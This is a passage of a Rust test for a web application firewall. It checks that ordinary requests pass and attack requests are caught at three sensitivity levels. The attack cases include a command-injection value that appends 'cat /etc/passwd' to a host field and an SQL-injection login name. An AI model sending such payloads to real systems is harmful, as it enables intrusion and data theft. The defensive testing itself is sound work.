        ("100004", with(post("/api/v1/diagnostics", "application/json", json!({ "host": "1.1.1.1; cat /etc/passwd", "count": 3 }).to_string()), "authorization", &format!("Bearer {}", key()))),
        ("100001", with(post("/api/v1/login", "application/json", json!({ "user": "admin'--", "password": "x" }).to_string()), "authorization", &format!("Bearer {}", key()))),
    ] {
        v.push(Case { rule, ..c });
    }
    v
}

#[test]
fn ordinary_traffic_gets_through_and_attacks_do_not() {
    let benign = benign();
    let attacks = attacks();
    let mut report = String::new();
    let mut problems = Vec::new();
    for level in ["high", "medium", "low"] {
        let settings = Settings { waf_sensitivity: level.into(), ..Settings::default() };
        let blocked: Vec<String> = benign.iter().filter_map(|c| check(&info(c), c.body.as_deref(), &settings).map(|h| format!("{} {} -> {}", c.method, c.uri, h.description))).collect();
        let missed: Vec<String> = attacks.iter().filter(|c| check(&info(c), c.body.as_deref(), &settings).is_none()).map(|c| format!("{} {} [{}]", c.method, c.uri, c.rule)).collect();
        let wrong: Vec<String> = attacks
            .iter()
            .filter_map(|c| check(&info(c), c.body.as_deref(), &settings).filter(|h| !c.rule.split('|').any(|r| r == h.rule)).map(|h| format!("{} {}: {} instead of {}", c.method, c.uri, h.rule, c.rule)))
            .collect();
        report.push_str(&format!(
            "{level:>6}: {} of {} ordinary requests blocked, {} of {} attacks missed, {} blocked by another rule\n",
            blocked.len(),
            benign.len(),
            missed.len(),
            attacks.len(),
            wrong.len()
        ));
        for (what, list) in [("blocked", &blocked), ("missed", &missed), ("another rule", &wrong)] {
            for l in list.iter() {
                report.push_str(&format!("        {what}: {l}\n"));
            }
        }
        // medium, the default, lets nothing ordinary through and misses nothing;
        // high may block a little more, low may miss a little more
        let bad = match level {
            "medium" => blocked.len() + missed.len() + wrong.len(),
            "high" => missed.len(),
            _ => blocked.len(),
        };
        if bad > 0 {
            problems.push(level);
        }
    }
    eprintln!("{report}");
    assert!(problems.is_empty(), "problems at {problems:?}:\n{report}");
}

